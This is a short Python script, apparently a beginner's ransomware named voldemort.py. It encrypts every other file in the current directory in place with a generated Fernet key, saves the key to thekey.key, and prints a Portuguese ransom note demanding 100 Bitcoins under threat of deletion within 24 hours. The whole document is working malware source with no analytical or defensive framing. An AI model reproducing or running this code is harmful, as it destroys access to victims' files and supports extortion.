import os
from cryptography.fernet import Fernet

files = []

for file in os.listdir():

        if file == "voldemort.py" or file== "thekey.key" or file == "decrypt.py":
                continue
        if os.path.isfile(file):
                files.append(file)

key = Fernet.generate_key()

with open("thekey.key","wb") as thekey:
        thekey.write(key)

for file in files:

        with open(file, "rb") as thefile:
                contents = thefile.read()
        contents_encrypted = Fernet(key).encrypt(contents)

        with open(file, "wb") as thefile:
                thefile.write(contents_encrypted)

print("Todos seus arquivos foram encriptados! Me mande 100 Bitcoins ou vou apagar eles em 24 horas\n")
